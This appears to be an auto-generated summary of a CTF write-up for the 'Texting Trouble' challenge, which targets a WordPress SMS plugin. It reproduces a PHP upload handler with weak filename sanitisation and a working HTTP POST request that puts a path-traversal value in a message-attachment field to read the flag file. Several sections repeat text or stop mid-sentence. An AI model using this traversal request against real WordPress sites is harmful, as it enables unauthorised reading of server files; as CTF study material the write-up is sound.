# Texting Trouble

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25CD6532209CB42E`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-WCUS-Capture-The-Flag/Texting-Trouble/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/Texting-Trouble/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

19 solves / 676 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

19 solves / 676 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Texting Trouble and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: After reading the source code a bit, this plugin, jotac, is kind of complex. Overall, this plugin is to automate SMS campaign, such as sending SMS messages to someone. First off, what's our objective in this challenge? Where's the flag? When we extracted the zip file, we can see that the flag file is in challenge-custom/flag.txt. Hmm... Maybe we need to somehow read the flag file or Remote Code Execution (RCE)? Let's find out! Due to the complexity of t

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Texting-Trouble)-[2024.09.22|17:47:22(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Texting-Trouble)-[2024.09.22|17:47:24(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
  inflating: .env                    
 extracting: challenge-custom/flag.txt  
   creating: challenge-custom/jotac/
  [..]
  inflating: docker-compose.yml      
  inflating: Dockerfile              
  inflating: Makefile
...
final class JOTAC_Plugin_Options {
    [...]
    public function process_upload_form() {
        if (isset($_FILES['file'])) {
            // Get the file information
            $file = $_FILES['file'];
            $filename = $file['name'];
            $filetmp = $file['tmp_name'];
            
            $sanitized_filename = stripslashes($filename);
            
            $upload_dir = wp_upload_dir();
            $upload_path = $upload_dir['baseurl'];

            $moved = move_uploaded_file($filetmp, $upload_path . '/' . $sanitized_filename);
            [...]
        }   
    }
}
...
final cla

### exploitation: Exploitation

Armed with above information, we can send the following HTTP POST request to get the flag! Flag: <REDACTED_FLAG>

Documented artifact:
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: {target_ip}:9092
Content-Type: application/x-www-form-urlencoded
Content-Length: 198

action=send_message&sec=6AGmIzDZktwJCaQt&formdata=jotac-plugin-messages%5bjot-message%5d%3danything%26jotac-plugin-messages%5bjot-attachment%5d%3d..%2f..%2f..%2f..%2f..%2f..%2fflag.txt&level=verbose

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-WCUS-Capture-The-Flag/Texting-Trouble/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/Texting-Trouble/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
